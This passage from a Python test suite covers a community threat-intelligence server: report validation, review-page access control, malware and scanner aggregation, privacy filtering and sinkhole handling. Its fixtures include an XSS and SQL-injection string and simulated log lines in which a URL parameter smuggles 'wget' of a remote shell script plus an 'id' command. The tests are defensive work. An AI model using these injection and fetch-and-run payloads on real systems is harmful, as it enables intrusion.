        bad = [b"", b"[]", b"{}", b"null", b"[" * 100000, b"\xff\xfe", b"9" * 100000, self.network(1, id="x"), self.network(1, id=5), self.network(1, date="2020-01-01"), self.network(1, date="9999-01-01"), self.network(1, date={}), {"date": DATE, "trails": []}]
        for number, content in enumerate(bad):
            self.assertEqual(self.post(content, address="5.6.%d.1" % number)[0], 400, repr(content)[:200])
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM networks").fetchone(), (0,))
        # one trail that cannot be read is left out, and the others are taken
        for more in ({"trail": ""}, {"trail": "x" * 513}, {"trail": "a\nb"}, {"trail": "\ud800"}, {"trail": 5}):
            self.assertEqual(self.post(self.network(1, self.entry("other.example"), self.entry(**more)), address="5.6.77.1")[0], 200, more)
            self.assertEqual(self.store.db.execute("SELECT t.trail FROM hits h JOIN trails t ON t.id = h.trail").fetchall(), [("other.example",)], more)
        # and what is said about one claims nothing when it cannot be
        for more, expected in (({"events": -1}, (1, 1, 0, 1, 0)), ({"events": 1e400}, (1, 1, 0, 1, 0)), ({"events": float("nan")}, (1, 1, 0, 1, 0)), ({"events": True}, (1, 1, 0, 1, 0)), ({"events": 10 ** 13}, (1, 1, 0, 1, 0)), ({"devices": "x"}, (5, 1, 0, 1, 0)),
                               ({"inbound": 7}, (5, 1, None, 1, 0)), ({"inbound": [1]}, (5, 1, None, 1, 0)), ({"connected": "yes"}, (5, 1, 0, None, 0)), ({"false_alarm": "x"}, (5, 1, 0, 1, 0))):
            self.assertEqual(self.post(self.network(1, self.entry(**more)), address="5.6.77.1")[0], 200, more)
            self.assertEqual(self.store.db.execute("SELECT events, devices, inbound, connected, marked FROM hits").fetchall(), [expected], more)
        self.assertEqual(self.post(self.network(1, 1, None, [], "x", version="<b>"), address="5.6.77.1")[0], 200)
        self.assertEqual(self.store.db.execute("SELECT version, trails, held FROM networks").fetchall(), [("?", 0, 0)])
        self.assertEqual(self.post(self.network(1, *[self.entry("t%d.example" % _, list="openphish.com") for _ in range(server.MAX_TRAILS + 50)]), address="5.6.78.1")[0], 200)
        self.assertLessEqual(self.store.db.execute("SELECT trails FROM networks").fetchone()[0], server.MAX_TRAILS)
        self.store.leave(None, json.dumps({"id": "%032x" % 1}).encode("ascii"))
        with self.store.lock, self.store.db:
            self.store.db.execute("DELETE FROM trails")
        self.assertEqual(self.post(b"not gzip", pack=False)[0], 400)
        self.assertEqual(self.post(b" " * (server.MAX_UNPACKED + 1))[0], 413)       # small when packed
        self.assertEqual(self.post(os.urandom(server.MAX_BODY + 1), pack=False)[0], 413)
        self.assertEqual(self.post(self.network(1), path="/v1/other")[0], 404)
        for content in (b"{}", b"[]", b'{"id": 5}', b'{"id": "\\ud800"}'):
            self.assertEqual(self.post(content, path="/v1/leave")[0], 400)
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM networks").fetchone(), (0,))
        self.assertEqual(self.post(self.network(1, self.entry("<script>alert(1)</script>'); DROP TABLE hits;--", list="openphish.com"), entry))[0], 200)
        self.store.refresh()
        self.assertEqual([_["trail"] for _ in self.rows("every")], ["evil.example"])

    def test_a_slow_sender_is_dropped(self):
        self.addCleanup(setattr, server, "MAX_WAIT", server.MAX_WAIT)
        server.MAX_WAIT = 0.5
        with socket.create_connection(("127.0.0.1", int(self.public.rsplit(":", 1)[1])), 10) as s:
            s.sendall(b"POST /v1/report HTTP/1.1\r\nHost: x\r\nContent-Length: 1000\r\n\r\n")
            started, answer = time.time(), b""
            while not answer and time.time() - started < 8:
                s.sendall(b"x")
                time.sleep(0.2)
                s.settimeout(0.05)
                try:
                    answer = s.recv(100)
                except socket.timeout:
                    pass
            self.assertIn(b" 408 ", answer)

    def test_the_page_is_closed(self):
        everything = ("/", "/review.js", "/api/overview", "/api/rows?view=urgent", "/api/trail?id=1")
        for path in everything:
            self.assertEqual([self.page(path, password=_)[0] for _ in (None, b"wrong")], [401, 401], path)
            self.assertEqual(self.ask(self.public + path.replace("/", "/", 1))[0] == 200, path == "/")      # not on the public port either
        self.assertEqual(self.page("/api/decide", {"trail": "evil.example", "kind": "false"}, password=b"wrong")[0], 401)
        for headers in ({"Content_Type": "text/plain"}, {"Sec_Fetch_Site": "cross-site"}):              # another page in the same browser
            self.assertEqual(self.page("/api/decide", {"trail": "evil.example", "kind": "false"}, **headers)[0], 403)
        self.assertEqual(self.store.false_alarms[0], b'{"confirmed": {}, "false_alarms": {}}')
        self.assertEqual(self.page("/")[0], 200)
        for _ in range(20):
            code = self.page("/", password=b"wrong")[0]
        self.assertEqual((code, self.page("/")[0]), (429, 429))
        _, servers = server.serve(os.path.join(self.dir), ("127.0.0.1", 0), ("127.0.0.1", 0))         # no password was set
        for _ in servers:
            self.addCleanup(_.server_close)
            self.addCleanup(_.shutdown)
        self.assertEqual(self.ask("http://127.0.0.1:%d/" % servers[1].server_address[1])[0], 403)

    def test_the_page_and_the_server_know_the_same_views(self):
        with open(os.path.join(os.path.dirname(server.__file__), "review.js")) as f:
            views = re.findall(r'(?:^\s+|views: \{ ?)"?([a-z-]+)"?: \["', f.read().split("var COLUMNS")[0], re.M)
        self.assertEqual(set(views), set(server.Store.LOOKS) | set(server.Store.NETWORKS) | set(server.Store.PARTS) | set(server.Store.FINDS) | {"told", "inside", "add", "fine", "skip", "false", "real", "journal", "findings"})

    def test_what_happened(self):
        """The first page and the filters, with an infected device, a noisy one and somebody who knocks everywhere"""

        self.store.published.load(["evil.example,vidar (malware),(static)", "ipify.example,ipinfo (suspicious),(static)"])
        knock = lambda events: self.entry("9.9.9.7", type="IP", list="blocklist.de", inbound=True, connected=False, events=events)
        places = {"5.5.1.1": "HR", "5.5.2.1": "TH"}
        self.store.countries.of = lambda address: places.get(address, "")
        self.assertFalse(self.page("/api/overview")[1]["ready"])        # or the page would say that nobody has malware
        self.post(self.network(1, self.entry(), self.entry("ipify.example", events=95, devices=4), knock(3)), address="5.5.1.1")
        self.post(self.network(2, knock(4)), address="5.5.2.1")
        self.store.refresh()
        self.assertTrue(self.page("/api/overview")[1]["ready"])
        seen = lambda more="": {_["trail"] for _ in self.rows("every", more)}
        self.assertEqual(seen(), {"evil.example", "ipify.example", "9.9.9.7"})
        for more, wanted in (("&kind=malware", {"evil.example"}), ("&kind=scanner", {"9.9.9.7"}), ("&from=inside", {"evil.example", "ipify.example"}), ("&from=outside", {"9.9.9.7"}), ("&cc=TH", {"9.9.9.7"}), ("&cc=SE", set()), ("&cc=%25", set()),
                             ("&many=1", {"9.9.9.7"}), ("&threat=vidar%20(malware)", {"evil.example"}), ("&from=inside&kind=suspicious", {"ipify.example"}), ("&from=inside&q=ip", {"ipify.example"})):
            self.assertEqual(seen(more), wanted, more)
        self.assertEqual({_["info"]: (_["trails"], _["networks"], _["asked"], _["came"]) for _ in self.rows("threats")}, {"vidar (malware)": (1, 1, 5, 0), "ipinfo (suspicious)": (1, 1, 95, 0), "known attacker": (1, 2, 0, 7)})
        for view in ("every", "threats"):       # the numbers on the filters: what is left with the others
            self.assertEqual(self.page("/api/rows?view=%s&from=inside&kind=malware" % view)[1]["kinds"], {"malware": 1, "suspicious": 1})
        first = self.page("/api/findings")[1]
        self.assertEqual(([_["trail"] for _ in first["malware"]], first["loud"][0]["trail"], first["asked"], first["contacted"], first["came"], first["shared"]), (["evil.example"], "ipify.example", 100, 2, 1, 1))
        self.assertEqual([(_["country"], _["malware"], [m["trail"] for m in _["most"]], _["attackers"]) for _ in first["people"]], [("TH", [], [], 1), ("HR", ["evil.example"], ["ipify.example", "evil.example"], 1)])
        self.page("/api/ignore", {"network": 1, "ignored": True, "note": "a test"})
        self.assertEqual(seen(), {"9.9.9.7"})

    def test_what_is_not_on_the_list(self):
        """The crowd finds new malware: from the log of one network to the page, also next to those who do not send it"""

        with open(config.TRAILS_FILE, "a") as f:
            f.write('cc,domain (suspicious),(static)\n1.2.3.4:443,metasploit (malware),(static)\nbad.example,vidar (malware),(static)\nipinfo.example,ipinfo (suspicious),(static)\n')
        attack = "potential remote code execution attempt (suspicious)"
        with open(os.path.join(self.dir, "%s.log" % DATE), "a") as f:
            def write(src, dst, kind, trail, info, reference="(static)"):
                f.write(_line(src, "4001", dst, "80", "TCP", kind, '"%s"' % trail, info, reference))
            for trail in ("(www.new).cc", "(new).cc (HTTP 200)", "(*).cc"):
                write("192.168.77.1", "10.0.0.53", "DNS", trail, "domain (suspicious)")
            write("192.168.77.1", "8.8.4.9", "URL", "(new).cc(/login?password=hunter2)", "domain (suspicious)")
            write("192.168.77.1", "10.0.0.53", "DNS", "bad.example", "vidar (malware)")
            write("192.168.77.4", "10.0.0.53", "DNS", "(api).ipinfo.example", "ipinfo (suspicious)")
            write("192.168.77.4", "1.2.3.4", "IPORT", "1.2.3.4:443 (connected, asked for pubsub.plex.tv)", "metasploit (malware)")
            for attacker in ("8.8.4.1", "8.8.4.2"):
                write(attacker, "192.168.77.3", "URL", "nas.of-user.example(/x?a=wget%20http:/5.6.7.8:43963/x.sh;id)", attack, "(heuristic)")
            write("192.168.77.9", "192.168.77.3", "URL", "nas.of-user.example(/x?a=wget%20http:/10.0.0.7/x.sh)", attack, "(heuristic)")
            write("192.168.77.1", "5.6.7.9", "IPORT", "5.6.7.9:8443", "potential periodic beaconing (suspicious)", "(heuristic)")
            write("192.168.77.1", "192.168.77.8", "IPORT", "192.168.77.8:8443", "potential periodic beaconing (suspicious)", "(heuristic)")
            write("8.8.4.2", "192.168.77.3", "URL", "nas.of-user.example(/x?a=wget%20http:/5.6.7.8:43963/x.sh?who=hunter2)", attack + " (+4 more)", "(heuristic)")
            write("192.168.77.6", "1.2.3.4", "IPORT", "1.2.3.4:443", "metasploit (malware) (+3 more)")     # what the sensor adds does not hide what it is
            write("192.168.77.6", "5.6.7.10", "IPORT", "5.6.7.10:9443 (only this device, since 2026-12-01)", "potential periodic beaconing (suspicious)", "(heuristic)")
            write("192.168.77.7", "10.0.0.53", "DNS", "(c2VjcmV0).tunnel-zone.example", "potential dns tunneling (suspicious)", "(heuristic)")
            write("192.168.77.7", "10.0.0.53", "DNS", "xqzkvjwpt.example (one of 14 names that do not exist)", "potential dga domains (suspicious)", "(heuristic)")
            write("192.168.77.7", "10.0.0.53", "IP", "192.168.77.7 (random names, dns tunnel)", "potential malware infection (suspicious)", "(heuristic)")
        report = community.report(DATE)
        found = {(_["how"], _["what"]): _ for _ in report["finds"]}
        self.assertEqual([(found[_]["infected"], found[_]["beside"]) for _ in (("tunnel", "tunnel-zone.example"), ("generated", "xqzkvjwpt.example"), ("beacon", "5.6.7.10:9443"))], [(1, []), (1, []), (0, ["1.2.3.4:443"])])
        self.assertEqual((found["server", "5.6.7.8:43963"]["info"], found["attack", "8.8.4.2"]["info"]), ("5.6.7.8:43963/x.sh", attack))
        self.assertEqual(set(found), {("tunnel", "tunnel-zone.example"), ("generated", "xqzkvjwpt.example"), ("beacon", "5.6.7.10:9443"), ("name", "new.cc"), ("name", "new.cc/login"), ("name", "www.new.cc"), ("name", "api.ipinfo.example"), ("name", "pubsub.plex.tv"), ("name", "host-of-user.evil.example"),
                                      ("server", "5.6.7.8:43963"), ("attack", "8.8.4.1"), ("attack", "8.8.4.2"), ("beacon", "5.6.7.9:8443")})
        self.assertEqual((found["server", "5.6.7.8:43963"]["sources"], found["name", "new.cc"]["beside"], found["beacon", "5.6.7.9:8443"]["beside"]), (2, ["bad.example"], ["bad.example"]))
        for secret in ("192.168.", "10.0.0.", "of-user.example", "hunter2", "own.example", "mine", "intranet", "c2VjcmV0"):
            self.assertNotIn(secret, json.dumps(report))
        config.ENABLE_COMMUNITY_FINDS = False
        less = community.report(DATE)
        self.assertEqual((less["finds"], less["trails"]), (None, report["trails"]))
        config.ENABLE_COMMUNITY_FINDS = None            # not set is on
        self.assertEqual(community.report(DATE), report)

        lines = ["cc,domain (suspicious),(static)", "bad.example,vidar (malware),(static)", "ipinfo.example,ipinfo (suspicious),(static)", "evil.example,x (malware),(static)", "1.2.3.4:443,metasploit (malware),(static)"]
        self.store.published.load(lines)
        self.store.countries.of = lambda address: {"5.5.1.1": "HR", "5.5.2.1": "TH"}.get(address, "")
        old = {"how": "generated", "what": "1fb7749e3424b0f5686a68874c6012c4.cloud.example", "info": "long domain (suspicious)", "events": 900}        # from a sensor before 3.6
        self.assertEqual(self.post(dict(report, id="%032x" % 1, finds=report["finds"] + [old]), address="5.5.1.1")[0], 200)
        self.assertEqual(self.post(self.network(2, self.entry("cc")), address="5.5.2.1")[0], 200)       # 4.0-rc6 has none
        self.store.refresh()

        def what(view, more=""):
            return {_["what"] for _ in self.rows(view, more)}
        self.assertEqual(what("fresh"), {"5.6.7.8:43963", "new.cc", "new.cc/login", "www.new.cc", "5.6.7.9:8443", "5.6.7.10:9443", "tunnel-zone.example", "xqzkvjwpt.example"})      # the malware server, and what an infected device did
        self.assertEqual(what("maybe"), {"8.8.4.1", "8.8.4.2", "pubsub.plex.tv"})                       # below a listed name there is nothing new
        self.assertEqual((self.rows("fresh")[0]["what"], what("fresh", "&q=8443")), ("5.6.7.8:43963", {"5.6.7.9:8443"}))
        self.assertRegex(self.rows("fresh")[0]["hosts"], r"\A1:[0-9a-f]{10}:HR\Z")                      # who it was
        self.store.decide("bad.example", "false", "a test")
        self.store.refresh()
        self.assertEqual((what("fresh"), what("maybe") - {"8.8.4.1", "8.8.4.2", "pubsub.plex.tv"}), ({"5.6.7.8:43963", "tunnel-zone.example", "xqzkvjwpt.example", "5.6.7.10:9443"}, {"new.cc", "new.cc/login", "www.new.cc", "5.6.7.9:8443"}))     # next to a false alarm is nothing
        self.store.decide("bad.example", None)
        self.store.published.load(lines + ["new.cc,domain (suspicious),(static)"])                      # the name itself is listed by now
        self.store.refresh()
        self.assertFalse({"new.cc", "www.new.cc"} & (what("fresh") | what("maybe")))
        self.store.published.load(lines[1:])                                                            # .cc has left the list, and what was below it says nothing
        self.store.refresh()
        self.assertFalse({"new.cc", "www.new.cc"} & what("fresh"))
        self.store.published.load(lines)
        self.store.refresh()
        cc = [_ for _ in self.rows("every") if _["trail"] == "cc"][0]
        self.assertEqual({_["country"]: (_["says_names"], len(_["names"])) for _ in self.rows("reporters", "&id=%d" % cc["id"])}, {"HR": (1, 3), "TH": (0, 0)})

        one = {"how": "name", "what": "ok.cc", "trail": "cc", "events": 5}                              # a stranger may send anything
        for wrong in ([], "x", 7, {"a": 1}, [None, 5, [], {}, dict(one, how="x"), dict(one, what="x.example"), dict(one, what="a b.cc"), dict(one, what="<b>.cc", trail="other"), dict(one, what=["x.cc"]),
                                             dict(one, how="server", what="192.168.1.1:80"), dict(one, how="server", what="<script>"), dict(one, how="attack", what="nas.local"), dict(one, beside=[5, "not-sent.example"]),
                                             {"how": "attack", "what": "8.8.4.1", "events": 1}]):
            self.assertEqual(self.post(self.network(3, self.entry("cc"), finds=wrong), address="5.5.3.1")[0], 200)
            if isinstance(wrong, list) and wrong:
                self.assertEqual({tuple(_) for _ in self.store.db.execute("SELECT how, what, beside FROM finds WHERE network = 3")}, {("name", "ok.cc", ""), ("attack", "8.8.4.1", "")})
                self.store.refresh()
                self.assertEqual(what("maybe"), {"8.8.4.1", "8.8.4.2", "pubsub.plex.tv", "ok.cc"})     # an attacker on two networks is still a bare address
        self.store.db.execute("UPDATE finds SET beside = 'bad.example' WHERE how = 'name' AND network = 3")
        self.store.refresh()
        self.assertIn("ok.cc", what("fresh"))
        self.assertEqual(self.post(self.network(3, self.entry("cc"), finds=[dict(one, what="n%d.cc" % _) for _ in range(2000)]), address="5.5.3.1")[0], 200)
        self.assertEqual(self.store.db.execute("SELECT COUNT(*) FROM finds WHERE network = 3").fetchone()[0], server.MAX_FINDS)
        self.store.db.execute("UPDATE finds SET beside = 'bad.example,evil.example' WHERE network = 3")
        self.store.refresh()
        self.assertFalse([_ for _ in what("fresh") if re.match(r"n\d", _)])                            # somebody who browses all day

        self.assertEqual(self.page("/api/decide", {"trail": "5.6.7.8:43963", "kind": "add", "reason": "malware server"})[0], 200)
        self.assertEqual(self.page("/api/decide", {"trail": ["new.cc", "www.new.cc", "new.cc/login"], "kind": "fine", "reason": "a shop"})[0], 200)
        self.store.refresh()
        self.assertEqual((what("fresh") & {"5.6.7.8:43963", "new.cc"}, [_["trail"] for _ in self.rows("add")], len(self.rows("fine"))), (set(), ["5.6.7.8:43963"], 3))
        self.assertNotIn("new.cc", self.ask(self.public + "/v1/false-alarms")[1])                      # those are only for us
        self.store.published.load(lines + ["5.6.7.8:43963,x (malware),(static)"])
        self.store.refresh()
        self.store.trim()
        self.assertEqual((self.rows("add"), what("fresh") & {"5.6.7.8:43963"}), ([], set()))             # published: done
        self.post({"id": "%032x" % 1}, path="/v1/leave")
        self.assertEqual({_[0] for _ in self.store.db.execute("SELECT DISTINCT network FROM finds")}, {3})

    def test_malicious_is_not_malware(self):
        self.store.published.load(["/bypass.php,bad script (malicious),(static)", "/owa/x.js,bad script (malicious),(static)", "evil.example,vidar (malware),(static)", "/gate.php,vidar (malware),(static)"])
        self.post(self.network(1, self.entry("/bypass.php", type="URL", inbound=True), self.entry("/gate.php", type="URL", inbound=True), self.entry("/owa/x.js", type="URL"), self.entry()))
        self.store.refresh()
        self.assertEqual({_["trail"]: _["what"] for _ in self.rows("every")}, {"/bypass.php": "scanner", "/gate.php": "scanner", "/owa/x.js": "malicious", "evil.example": "malware"})
        self.assertEqual({_["trail"] for _ in self.rows("inside")}, {"evil.example", "/owa/x.js"})         # both are looked at
        self.store.decide("harmless.example", "fine")
        self.assertEqual(self.page("/api/overview")[1]["fine"], 1)

    def test_pages_on_own_servers_stay_at_home(self):
        with open(config.TRAILS_FILE, "a") as f:
            f.write("/x.js,bad script (malicious),(static)\n/form?user=,bad script (malicious),(static)\n")
        with open(os.path.join(self.dir, "%s.log" % DATE), "w") as f:
            for dst, trail in (("192.168.77.9", "(hr.our-clinic.com)/x.js"), ("8.8.4.4", "(192.168.77.9)/x.js"), ("8.8.4.4", "(shop.example.com)/x.js"), ("8.8.4.4", "(router.example.com)/form?user=(me)"), ("192.168.77.9", "(10.0.0.7)/form?user=(me)")):
                f.write(_line("192.168.77.5", "40001", dst, "80", "TCP", "URL", trail, "bad script (malicious)", "(static)"))
        report = community.report(DATE)
        self.assertEqual(sorted(_["what"] for _ in report["finds"]), ["router.example.com/form", "shop.example.com/x.js"])
        self.assertEqual({_["trail"] for _ in report["trails"]}, {"/x.js", "/form?user="})              # that it happened is still told
        old = {"how": "name", "what": "192.168.77.9/form", "trail": "/form?user=", "events": 1}           # 4.0-rc6 sent these
        checked = server.checked(json.dumps(dict(report, id="0" * 32, finds=report["finds"] + [old])).encode("utf8"))
        self.assertEqual((sorted(_[1] for _ in checked[5]), checked[6]), (["router.example.com/form", "shop.example.com/x.js"], checked[6]))
        self.assertFalse([_ for _ in checked[6] if "finds" in str(_)])

    def test_how_many_devices_a_network_has(self):
        self.store.published.load(["evil.example,vidar (malware),(static)", "ipify.example,ipinfo (suspicious),(static)"])
        self.post(self.network(1, self.entry(devices=3), setup={"os": "debian 13", "sensors": 2, "devices": [300, 12]}))
        self.post(self.network(2, self.entry(devices=3), self.entry("ipify.example", devices=389), setup={"os": "debian 13", "sensors": 1}), address="5.5.2.1")       # rc6 does not count
        self.post(self.network(3, self.entry(devices=40), setup={"devices": [1]}), address="5.5.3.1")      # sees only the router
        for number, bad in enumerate((7, [], [0], [-1], [True], ["5"], [10 ** 9], {"a": 1}), 4):
            self.assertEqual(self.post(self.network(number, self.entry(devices=2), setup={"devices": bad}), address="5.5.%d.1" % number)[0], 200)
        self.store.refresh()
        found = {_["id"]: (_["sizes"], _["least"]) for _ in self.rows("networks")}
        self.assertEqual([found[_] for _ in (1, 2, 3)], [([300, 12], 3), (None, 389), ([1], 40)])
        self.assertEqual({found[_] for _ in range(4, 12)}, {(None, 2)})
        trail = [_ for _ in self.rows("every") if _["trail"] == "evil.example"][0]
        self.assertEqual({_["id"]: (_["devices"], _["sizes"], _["least"]) for _ in self.rows("reporters", "&id=%d" % trail["id"])}[1], (3, [300, 12], 3))
        self.assertEqual((self.page("/api/network?id=1")[1]["sizes"], self.page("/api/network?id=2")[1]["least"]), ([300, 12], 389))
        overview = self.page("/api/overview")[1]["contributors"]
        self.assertEqual((overview["devices"], overview["exact"]), (312 + 389 + 40 + 8 * 2, False))
        self.assertEqual({_["id"]: _["least"] for _ in self.page("/api/findings")[1]["people"]}.get(11), 2)

    def test_the_page_does_not_count_the_reports_of_everybody(self):
        # with 30 contributors of the usual size the first page took nine seconds, and with 300 there was none
        self.store.published.load(["evil.example,vidar (malware),(static)", "bad.example,vidar (malware),(static)"])
        for number in (1, 2):
            self.post(self.network(number, self.entry(devices=7), self.entry("bad.example", events=99)), address="5.6.%d.1" % number)
        self.store.refresh()
        shown = lambda: [(_["least"], _["contacted"], sorted(_["malware"]), _["malwares"], _["most"][0]["decided"]) for _ in self.rows("networks")]
        with mock.patch.object(self.store, "_digest", side_effect=AssertionError):
            self.assertEqual(shown(), [(7, 2, ["bad.example", "evil.example"], 2, None)] * 2)
            self.page("/api/decide", {"trail": "bad.example", "kind": "false", "reason": "a test"})        # a decision shows at once
            self.assertEqual(shown(), [(7, 2, ["evil.example"], 1, "false")] * 2)
            self.page("/api/findings")
        self.post(self.network(1, self.entry()), address="5.6.1.1")         # a new report is counted again, and only that one
        with mock.patch.object(self.store, "_digest", wraps=self.store._digest) as counted:
            self.store.refresh()
            self.store.refresh()
            self.assertEqual([_[0][1] for _ in counted.call_args_list], [1])
        self.assertEqual(sorted(_["contacted"] for _ in self.rows("networks")), [1, 2])

        count = self.store._digest

        def late(db, ident):        # another report while the first is being counted
            retval = count(db, ident)
            self.post(self.network(2, self.entry("bad.example")), address="5.6.2.1")
            return retval
        self.post(self.network(2, self.entry()), address="5.6.2.1")
        with mock.patch.object(self.store, "_digest", late):
            self.store.refresh()
        self.store.refresh()
        self.assertEqual({_["id"]: _["most"][0]["trail"] for _ in self.rows("networks")}[2], "bad.example")
        with self.store.lock, self.store.db:
            self.store.db.execute("DELETE FROM digest")
        with mock.patch.object(server.time, "time", side_effect=iter(range(int(time.time()), int(time.time()) + 9000, 3)).__next__):      # everything takes long
            self.assertEqual(self.store._read(lambda db: self.store._sent(db, [1, 2])), [{}, {}])

    def test_what_was_counted_is_there_after_a_restart(self):
        for number in range(1, 6):
            self.trusted(number)
        self.store.published.load(["evil.example,vidar (malware),(static)"])
        self.store.refresh()
        again = server.Store(self.dir)
        self.assertEqual((again.ready, again.active, again.rows("every")["total"], again.front), (True, 5, 1, self.store.front))
        again.db.execute("ALTER TABLE seen ADD COLUMN later TEXT")          # of another version: counted anew
        self.assertFalse(server.Store(self.dir).ready)

    def test_a_click_does_not_wait_for_the_count(self):
        self.post(self.network(1))
        done, wait = threading.Event(), threading.Event()
        with mock.patch.object(self.store, "_refresh", side_effect=lambda: (wait.wait(20), done.set())):
            started = time.time()
            for _ in range(3):          # one is at work, one waits, the third has nothing to add
                self.assertEqual(self.page("/api/ignore", {"network": 1, "ignored": True, "note": "a test"})[0], 200)
            self.assertLess(time.time() - started, 12)
            self.assertFalse(done.is_set())
            wait.set()
            self.assertTrue(done.wait(10))
            with self.store.counting:
                pass

    def test_every_bar_leads_to_the_contributors_it_counts(self):
        # "Computer, 3 to 4 cores" led to "Nothing with Computer here": the setup says "physical"
        self.store.published.load(["evil.example,vidar (malware),(static)"])
        for number, setup in enumerate(({"os": "debian 13", "machine": "physical", "cores": 4, "container": False}, {"os": "ubuntu 24.04", "machine": "virtual", "cores": 12, "container": True},
                                        {"os": "ubuntu 24.04", "machine": "virtual", "cores": 12, "container": False}, {"os": "debian 13", "machine": "Raspberry Pi 3", "cores": 4})):
            self.post(self.network(number, self.entry(), setup=setup), address="5.6.%d.1" % number)
        self.store.refresh()
        said = self.page("/api/overview")[1]["contributors"]
        bars = [tuple(_) for _ in said["hardware"] + said["systems"]]
        self.assertGreater(len(bars), 5)
        self.assertEqual(bars, [(name, len(self.rows("networks", "&q=" + urllib.parse.quote(name)))) for name, _ in bars])
        self.assertEqual(self.rows("networks", "&q=container")[0]["system"], "Container")

    def test_a_name_that_leads_to_a_sinkhole(self):
        """The domain is what is worth knowing: the address of the sinkhole is on the list already"""

        with open(os.path.join(self.dir, "%s.log" % DATE), "w") as f:
            f.write(_line("9.9.9.9", "53", "192.168.77.5", "40001", "UDP", "DNS", "(cc.taken-over).com", "sinkholed by shadowserver (malware)", "(heuristic)")
                    + _line("192.168.77.1", "53", "192.168.77.6", "40002", "UDP", "DNS", "(cc.taken-over).com", "sinkholed by shadowserver (malware)", "(heuristic)")
                    + _line("9.9.9.9", "53", "192.168.77.5", "40003", "UDP", "DNS", "(host).lan", "sinkholed by shadowserver (malware)", "(heuristic)"))
        finds = community.report(DATE)["finds"]
        self.assertEqual([(_["how"], _["what"], _["devices"], _["info"]) for _ in finds], [("sinkhole", "cc.taken-over.com", 2, "sinkholed by shadowserver (malware)")])
        self.assertNotIn("192.168", json.dumps(finds))
        self.post(self.network(1, finds=finds + [{"how": "name", "what": "a3kswcv0avjhs9jc.ddns.example", "trail": "ddns.example", "info": "dynamic domain (suspicious)", "events": 3}, {"how": "name", "what": "cam.ddns.example", "trail": "ddns.example", "info": "dynamic domain (suspicious)", "events": 3}]))
        self.store.published.load(["evil.example,vidar (malware),(static)", "ddns.example,dynamic domain (suspicious),(static)"])
        self.store.refresh()
        self.assertEqual([(_["what"], _["how"]) for _ in self.rows("fresh")][:1], [("cc.taken-over.com", "sinkhole")])        # one network is enough
        self.assertNotIn("cam.ddns.example", [_["what"] for _ in self.rows("fresh")])

    def test_the_address_of_a_sinkhole_is_not_asked_about(self):
        """There is nothing to decide about it, only about the name that led there"""

        with open(os.path.join(self.dir, "trails.csv"), "a") as f:
            f.write("9.8.7.6,sinkhole unknown (malware),(static)\n")
        with open(os.path.join(self.dir, "%s.log" % DATE), "w") as f:
            f.write(_line("192.168.77.5", "-", "9.8.7.6", "-", "-", "IP", '"9.8.7.6 (cc.taken-over.com)"', "sinkhole unknown (malware) (retro, seen since 2026-12-01 10:00:00)", "(static)"))
        sent = community.report(DATE)
        self.assertEqual([(_["how"], _["what"], _["devices"]) for _ in sent["finds"]], [("sinkhole", "cc.taken-over.com", 1)])
        self.store.published.load(["evil.example,vidar (malware),(static)", "9.8.7.6,sinkhole unknown (malware),(static)"])
        self.post(self.network(1, self.entry(), self.entry("9.8.7.6", type="IP"), finds=sent["finds"]))
        self.store.refresh()
        self.assertEqual(([_["trail"] for _ in self.rows("inside")], [_["what"] for _ in self.rows("fresh")], self.page("/api/overview")[1]["inside"]), (["evil.example"], ["cc.taken-over.com"], 1))
        self.assertIn("9.8.7.6", [_["trail"] for _ in self.rows("every")])

    def test_the_queue_and_what_is_ignored(self):
        """Malware from inside waits from the first day on. What is ignored is gone until many more networks see it, or somebody reports it"""

        self.store.published.load(["evil.example,vidar (malware),(static)", "cc,domain (suspicious),(static)", "9.8.7.6,mass scanner (suspicious),(static)"])
        name = {"how": "name", "what": "new.cc", "trail": "cc", "events": 5}
        waiting = lambda: ([_["trail"] for _ in self.rows("inside")], [_["what"] for _ in self.rows("fresh")])

        def report(number):
            self.assertEqual(self.post(self.network(number, self.entry(), self.entry("cc"), self.entry("9.8.7.6", type="IP"), finds=[name]), address="5.5.%d.1" % number)[0], 200)
            self.store.refresh()
        report(1)
        self.assertEqual(waiting(), (["evil.example"], []))         # nobody has to decide about .cc, or about a name one network saw
        report(2)
        self.assertEqual(waiting(), (["evil.example"], ["new.cc"]))
        self.assertEqual(self.page("/api/overview")[1]["inside"], 1)
        self.assertEqual(self.page("/api/decide", {"trail": ["evil.example", "new.cc"], "kind": "skip"})[0], 200)
        self.assertEqual((waiting(), len(self.rows("skip")), self.page("/api/overview")[1]["skip"]), (([], []), 2, 2))
        first = self.page("/api/findings")[1]
        self.assertEqual((first["malware"], first["malwares"], [_["malware"] for _ in first["people"]]), ([], 0, [[], []]))
        self.assertNotIn("evil.example", self.ask(self.public + "/v1/false-alarms")[1])
        report(3)
        self.assertEqual(waiting(), ([], []))
        report(4)                                                   # twice as many
        self.assertEqual((waiting(), self.rows("skip")), ((["evil.example"], ["new.cc"]), []))
        self.store.decide(["evil.example", "new.cc"], "skip")
        self.assertEqual(self.post({"kind": "look", "trail": "evil.example"}, address="5.5.9.1", path="/v1/tell")[1]["answer"], "skip")
        self.assertEqual((waiting(), [_["trail"] for _ in self.rows("told")]), ((["evil.example"], []), ["evil.example"]))
        self.store.decide("evil.example", "real")
        report(5)
        report(6)
        self.assertEqual(waiting()[0], [])                          # looked at is looked at

    def test_keep_and_harmless_do_not_hold_for_ever(self):
        """A name gets a new owner. After half a year it is asked about once more, with the old reason, if somebody still contacts it"""

        self.store.published.load(["evil.example,vidar (malware),(static)", "cc,domain (suspicious),(static)"])
        for number in (1, 2):
            self.post(self.network(number, self.entry(), self.entry("cc"), finds=[{"how": "name", "what": "new.cc", "trail": "cc", "events": 5}]), address="5.5.%d.1" % number)
        self.store.refresh()
        self.store.decide("evil.example", "real", "Vidar, on ThreatFox")
        self.store.decide(["new.cc", "nobody.example"], "fine", "a shop")
        self.store.decide("false.example", "false", "a bridge of Tor")

        def older(days):
            with self.store.lock, self.store.db:
                self.store.db.execute("UPDATE decisions SET at = at - ?", (days * 86400,))
            self.store.refresh()
        waiting = lambda: [(_.get("trail") if view == "inside" else _["what"], _["was"], _["reason"]) for view in ("inside", "fresh") for _ in self.rows(view)]
        older(server.ASK_AGAIN - 1)
        self.assertEqual((waiting(), len(self.rows("real")), len(self.rows("fine"))), ([], 1, 2))
        older(2)
        self.assertEqual(waiting(), [("evil.example", "real", "Vidar, on ThreatFox"), ("new.cc", "fine", "a shop")])
